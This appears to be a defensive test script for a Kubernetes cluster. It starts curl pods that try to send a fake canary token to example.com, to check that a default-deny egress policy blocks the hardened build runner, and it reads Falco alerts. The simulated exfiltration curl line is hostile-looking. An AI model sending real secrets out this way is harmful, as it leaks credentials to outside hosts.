#!/usr/bin/env bash
set -euo pipefail

NS="fortress-runners"
CANARY="fortress-canary-demo-only-not-real"

echo "[1/3] Testing unprotected runner pod (no egress block)..."
kubectl run sim-unprotected -n "$NS" --image=curlimages/curl:8.11.1 --restart=Never \
  --labels="role=unprotected-runner" \
  --env="CANARY_TOKEN=$CANARY" \
  -- sh -c 'curl -sS -m 5 --data-urlencode "leak=$CANARY" https://example.com >/dev/null && echo "UNPROTECTED_EGRESS_SUCCEEDED"'

kubectl logs -n "$NS" sim-unprotected || true
kubectl delete pod -n "$NS" sim-unprotected --ignore-not-found

echo "[2/3] Testing hardened build-runner pod (default-deny egress active)..."
kubectl run sim-hardened -n "$NS" --image=curlimages/curl:8.11.1 --restart=Never \
  --labels="role=build-runner" \
  --env="CANARY_TOKEN=$CANARY" \
  -- sh -c 'if curl -sS -m 5 --data-urlencode "leak=$CANARY" https://example.com >/dev/null 2>&1; then echo "ERROR_EGRESS_ALLOWED"; else echo "BLOCKED_BY_NETWORK_POLICY"; fi'

kubectl logs -n "$NS" sim-hardened || true
kubectl delete pod -n "$NS" sim-hardened --ignore-not-found

echo "[3/3] Checking recent Falco runtime alerts..."
kubectl logs -n falco -l app.kubernetes.io/name=falco --tail=20 || true
